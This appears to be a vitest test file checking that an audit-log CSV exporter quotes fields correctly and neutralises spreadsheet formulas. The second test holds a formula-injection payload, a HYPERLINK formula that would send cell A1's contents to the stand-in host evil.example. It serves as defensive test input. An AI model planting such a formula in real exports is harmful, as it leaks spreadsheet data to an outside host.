import { describe, expect, it } from 'vitest';
import Papa from 'papaparse';

import { buildAuditLogCsv } from '@/components/settings/audit-log-csv';

const HEADER = ['Timestamp', 'User ID', 'Action', 'Entity Type', 'Entity ID', 'Metadata'];

function parse(csv: string): string[][] {
  const result = Papa.parse<string[]>(csv);
  expect(result.errors).toEqual([]);
  return result.data;
}

describe('audit log CSV (RFC 4180 + INV-SEC-111)', () => {
  it('quotes comma-bearing timestamps and JSON metadata so every row keeps six columns', () => {
    const csv = buildAuditLogCsv(
      [
        {
          created_at: '2026-01-01T10:00:00Z',
          user_id: 'u1',
          action: 'update',
          entity_type: 'student',
          entity_id: 'e1',
          metadata: { name: 'Alice', note: 'a,"b"\nc' },
        },
      ],
      () => 'Jan 01, 2026, 10:00 AM'
    );
    const rows = parse(csv);
    expect(rows).toEqual([
      HEADER,
      [
        'Jan 01, 2026, 10:00 AM',
        'u1',
        'update',
        'student',
        'e1',
        '{"name":"Alice","note":"a,\\"b\\"\\nc"}',
      ],
    ]);
    expect(csv.split('\r\n')).toHaveLength(2);
  });

  it('neutralizes a cell that starts with "=" so a spreadsheet cannot run it as a formula', () => {
    const csv = buildAuditLogCsv(
      [
        {
          created_at: '2026-01-01T10:00:00Z',
          user_id: null,
          action: '=HYPERLINK("http://evil.example/?x="&A1,"OK")',
          entity_type: 'grade',
          entity_id: null,
          metadata: null,
        },
      ],
      () => 'ts'
    );
    const [, row] = parse(csv);
    expect(row).toEqual([
      'ts',
      'System',
      `'=HYPERLINK("http://evil.example/?x="&A1,"OK")`,
      'grade',
      '',
      '{}',
    ]);
  });
});
